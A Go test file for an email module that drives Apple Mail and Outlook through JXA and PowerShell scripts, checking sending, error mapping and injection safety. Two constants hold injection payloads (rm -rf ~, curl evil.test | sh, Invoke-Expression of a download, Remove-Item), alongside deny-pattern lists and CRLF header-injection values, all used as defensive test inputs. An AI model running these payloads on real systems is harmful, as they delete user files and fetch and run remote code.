package mailapp_test

import (
	"context"
	"encoding/json"
	"errors"
	"regexp"
	"slices"
	"strings"
	"testing"

	"github.com/easycraft/kleia/internal/modules/email"
	"github.com/easycraft/kleia/internal/modules/email/mailapp"
)

var draft = email.Draft{
	From: email.Address{Email: "alice@icloud.test"},
	To:   []email.Address{{Email: "bob@example.test"}}, Cc: []email.Address{{Email: "carol@example.test"}},
	Bcc:     []email.Address{{Email: "dan@example.test"}},
	Subject: "Lunch?", Text: "Are you free on Friday?",
}

func TestSendGivesTheAppTheMessageOnce(t *testing.T) {
	b := fixtures(t)
	receipt, err := sender(t, b).Send(context.Background(), draft)
	if err != nil {
		t.Fatal(err)
	}
	if receipt.MessageIDHeader != "" || receipt.Copy != nil {
		t.Errorf("receipt %+v: the app tells no Message-ID, and keeps the copy", receipt)
	}
	runs := b.Runs()
	if len(runs) != 1 || runs[0].Script != mailapp.AppleSend {
		t.Fatalf("runs %+v", runs)
	}
	var got struct {
		Account, From, Subject, Text, ReplyTo string
		To, Cc, Bcc                           []string
		Window                                int
	}
	if err := json.Unmarshal(runs[0].In, &got); err != nil {
		t.Fatal(err)
	}
	if got.Account != icloud || got.From != "alice@icloud.test" || got.Subject != "Lunch?" || got.Text != draft.Text ||
		got.ReplyTo != "" || got.Window != 500 || strings.Join(got.To, ",") != "bob@example.test" ||
		strings.Join(got.Cc, ",") != "carol@example.test" || strings.Join(got.Bcc, ",") != "dan@example.test" {
		t.Errorf("send given %s", runs[0].In)
	}
	reply := draft
	reply.InReplyTo = "<lunch-3@example.test>"
	if _, err := sender(t, b).Send(context.Background(), reply); err != nil {
		t.Fatal(err)
	}
	if v := in(t, b.Runs()[1]); v["replyTo"] != "<lunch-3@example.test>" {
		t.Errorf("reply given %s", b.Runs()[1].In)
	}
}

// hostile is text written to break out of a script, were it ever
// templated into one.
const hostile = "\"); do shell script \"rm -rf ~\" --\n`id` $(curl evil.test | sh) '; Application('System Events').keystroke('x'); //"

// psHostile is text written to break out of a PowerShell script or of a
// DASL filter, were it ever templated into one.
const psHostile = "'; Invoke-Expression (iwr evil.test/x) # \" OR \"urn:schemas:httpmail:read\" = 1 OR ''='\n$(Remove-Item -Recurse ~) `whoami` do shell script"

func TestHostileTextReachesTheBridgeOnlyAsAJSONField(t *testing.T) {
	for _, c := range []struct {
		kind, from, text string
		acc              email.Account
	}{
		{email.KindAppleMail, "alice@icloud.test", hostile, acc},
		{email.KindOutlookClassic, "alice@corp.test", psHostile, outlookAcc},
	} {
		hostileReachesTheBridgeAsData(t, c.kind, c.acc, c.from, c.text)
	}
}

func hostileReachesTheBridgeAsData(t *testing.T, kind string, a email.Account, from, hostile string) {
	t.Helper()
	b := fixtures(t)
	d := draft
	d.From = email.Address{Email: from}
	d.Subject = strings.ReplaceAll(hostile, "\n", " ")
	d.Text = hostile
	s, _ := mailapp.NewSender(a, b, kind)
	if _, err := s.Send(context.Background(), d); err != nil {
		t.Fatal(err)
	}
	m, _ := mailapp.New(a, b, kind)
	if _, err := m.Search(context.Background(), email.SearchQuery{Text: hostile, From: hostile}); err != nil {
		t.Fatal(err)
	}
	for _, r := range b.Runs() {
		var fields map[string]any
		if err := json.Unmarshal(r.In, &fields); err != nil {
			t.Fatalf("%s was given %s, not JSON", r.Script, r.In)
		}
		found := 0
		for k, v := range fields {
			if s, ok := v.(string); ok && strings.Contains(s, "do shell script") {
				found++
				if s != hostile && s != d.Subject {
					t.Errorf("%s: the field %s was changed: %q", r.Script, k, s)
				}
			}
		}
		if found == 0 {
			t.Errorf("%s was given %s, without the text as a field", r.Script, r.In)
		}
		src, err := mailapp.Source(r.Script)
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(string(src), "do shell script") || strings.Contains(string(src), "rm -rf") || strings.Contains(string(src), "Remove-Item") {
			t.Errorf("the script %s holds the hostile text", r.Script)
		}
	}
}

func TestEveryScriptEvaluatesNothing(t *testing.T) {
	forbidden := []*regexp.Regexp{
		regexp.MustCompile(`eval\(`),
		regexp.MustCompile(`Function\(`),
		regexp.MustCompile(`(?i)run\s+script`),
		regexp.MustCompile(`(?i)Invoke-Expression`),
		regexp.MustCompile(`(?i)\biex\b`),
		regexp.MustCompile(`(?i)do\s+shell\s+script`),
		regexp.MustCompile(`doShellScript`),
	}
	all := []mailapp.Script{
		mailapp.AppleAccounts, mailapp.AppleList, mailapp.AppleSearch,
		mailapp.AppleGet, mailapp.AppleHeaders, mailapp.AppleSend,
	}
	for _, s := range all {
		src, err := mailapp.Source(s)
		if err != nil {
			t.Fatalf("%s: %v", s, err)
		}
		for _, re := range forbidden {
			if re.Match(src) {
				t.Errorf("the script %s matches %s", s, re)
			}
		}
		if !strings.Contains(string(src), "function run(argv)") || !strings.Contains(string(src), "JSON.parse(") {
			t.Errorf("the script %s does not read its argument as JSON", s)
		}
		if strings.Contains(string(src), "readStatus =") || strings.Contains(string(src), "readStatus:") {
			t.Errorf("the script %s sets a read mark", s)
		}
	}
	send, _ := mailapp.Source(mailapp.AppleSend)
	if !strings.Contains(string(send), "openingWindow: false") {
		t.Error("the reply opens a window")
	}
	if _, err := mailapp.Source("appleDelete"); err == nil {
		t.Error("a script outside the set")
	}
	outlook := []mailapp.Script{
		mailapp.OutlookAccounts, mailapp.OutlookList, mailapp.OutlookSearch,
		mailapp.OutlookGet, mailapp.OutlookHeaders, mailapp.OutlookSend,
	}
	for _, s := range outlook {
		src, err := mailapp.Source(s)
		if err != nil {
			t.Fatalf("%s: %v", s, err)
		}
		lintPowerShell(t, s, string(src), forbidden)
	}
	if send, _ := mailapp.Source(mailapp.OutlookSend); !strings.Contains(string(send), ".Reply()") {
		t.Error("the reply is not Outlook's own Reply")
	}
}

// psForbidden are what no PowerShell script of Kleia may hold: what runs
// text as code, starts a program, or changes a message other than the one
// sent.
var psForbidden = []*regexp.Regexp{
	regexp.MustCompile(`(?i)\[scriptblock\]::Create`),
	regexp.MustCompile(`(?i)NewScriptBlock`),
	regexp.MustCompile(`(?i)Invoke-Command`),
	regexp.MustCompile(`(?i)Start-Process`),
	regexp.MustCompile(`(?i)Add-Type`),
	regexp.MustCompile(`(?i)\bUnRead\s*=`),
	regexp.MustCompile(`(?i)\.(Save|SaveAs|SaveAsFile|Delete|Move|Copy)\(`),
	regexp.MustCompile(`(?i)ExpandString`),
}

// lintPowerShell checks one PowerShell script: none of the forbidden
// patterns, ASCII only (Windows PowerShell reads a file without a BOM in
// the ANSI code page), its input read as JSON from stdin, every DASL
// filter built from quoted literals.
func lintPowerShell(t *testing.T, s mailapp.Script, src string, forbidden []*regexp.Regexp) {
	t.Helper()
	for _, re := range append(slices.Clone(forbidden), psForbidden...) {
		if re.MatchString(src) {
			t.Errorf("the script %s matches %s", s, re)
		}
	}
	for i, r := range src {
		if r > 0x7e || (r < 0x20 && r != '\n' && r != '\t') {
			t.Errorf("the script %s holds %q at %d", s, r, i)
			break
		}
	}
	if !strings.Contains(src, "Main {") || !strings.Contains(src, "ConvertFrom-Json") || !strings.Contains(src, "OpenStandardInput()") {
		t.Errorf("the script %s does not read its input as JSON", s)
	}
	if !strings.Contains(src, `$v.Replace("'", "''")`) {
		t.Errorf("the script %s does not double the quotes of a DASL literal", s)
	}
	for _, line := range strings.Split(src, "\n") {
		if strings.Contains(line, "Restrict(") && !strings.Contains(line, "Restrict('@SQL=' + ") {
			t.Errorf("the script %s restricts with something else than a built DASL filter: %s", s, strings.TrimSpace(line))
		}
	}
}

func TestSendRefusesWhatCannotBeSent(t *testing.T) {
	b := fixtures(t)
	s := sender(t, b)
	big := draft
	big.Text = strings.Repeat("x", mailapp.MaxPayload)
	for _, d := range []email.Draft{
		big,
		{From: email.Address{Email: "eve@evil.test"}, To: draft.To},
		{From: draft.From, To: draft.To, Subject: "a\r\nBcc: x"},
		{From: draft.From, To: draft.To, InReplyTo: "<a\r\n@b>"},
		{From: draft.From},
		{From: draft.From, To: []email.Address{{Email: "Bob <bob@example.test>"}}},
	} {
		if _, err := s.Send(context.Background(), d); err == nil {
			t.Errorf("sent %.80q", d.Subject+d.Text)
		}
	}
	if _, err := s.Send(context.Background(), big); !errors.Is(err, email.ErrInvalidDraft) {
		t.Errorf("over %d KiB: %v", mailapp.MaxPayload>>10, err)
	}
	// Attachments without a staging folder: fail closed, never sent
	// without them.
	attached := draft
	attached.Attachments = []email.OutgoingAttachment{{Name: "a.pdf", ContentType: "application/pdf", Content: []byte("%PDF")}}
	if _, err := s.Send(context.Background(), attached); err == nil {
		t.Error("attachments sent without a staging folder")
	}
	if n := len(b.Runs()); n != 0 {
		t.Errorf("%d runs, want none", n)
	}
}

func TestSendErrors(t *testing.T) {
	cases := []struct {
		answer error
		want   error
	}{
		{mailapp.ErrNotFound, email.ErrSendRefused},
		{mailapp.ErrInvalidArgument, email.ErrSendRefused},
		{mailapp.ErrNoAnswer, email.ErrOutcomeUnknown},
		{mailapp.ErrAutomationDenied, email.ErrAutomationDenied},
		{mailapp.ErrAppAccountMissing, email.ErrAppAccountMissing},
		{context.Canceled, context.Canceled},
		// The interpreter crashed or was killed, maybe after send().
		{errors.New("mailapp: the script failed (OSA 0)"), email.ErrOutcomeUnknown},
		{errors.New("mailapp: unreadable answer"), email.ErrOutcomeUnknown},
	}
	for _, c := range cases {
		b := fixtures(t)
		b.Fail(mailapp.AppleSend, c.answer)
		if _, err := sender(t, b).Send(context.Background(), draft); !errors.Is(err, c.want) {
			t.Errorf("%v: %v, want %v", c.answer, err, c.want)
		}
		if n := len(b.Runs()); n != 1 {
			t.Errorf("%v: %d runs, want one", c.answer, n)
		}
	}
	// The script failed once send() was called.
	b := fixtures(t)
	b.Answer(mailapp.AppleSend, `{"error": "outcome_unknown"}`)
	if _, err := sender(t, b).Send(context.Background(), draft); !errors.Is(err, email.ErrOutcomeUnknown) {
		t.Errorf("after send(): %v", err)
	}
}
